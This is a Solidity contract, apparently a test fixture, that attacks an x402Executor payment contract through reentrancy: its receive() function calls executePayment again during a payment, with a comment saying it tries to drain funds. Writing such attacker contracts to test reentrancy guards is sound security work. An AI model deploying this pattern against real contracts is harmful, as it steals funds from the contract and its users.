// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {x402Executor} from "../x402Executor.sol";

contract MaliciousBatchPay {
    x402Executor public immutable executor;
    bool internal reentered;

    constructor(address executorAddress) {
        executor = x402Executor(executorAddress);
    }

    function attack(address payable recipient, uint256 amount) external {
        executor.executePayment(recipient, amount);
    }

    receive() external payable {
        if (!reentered) {
            reentered = true;
            // Attempt to re-enter and drain funds
            executor.executePayment(payable(msg.sender), msg.value);
        }
    }
}
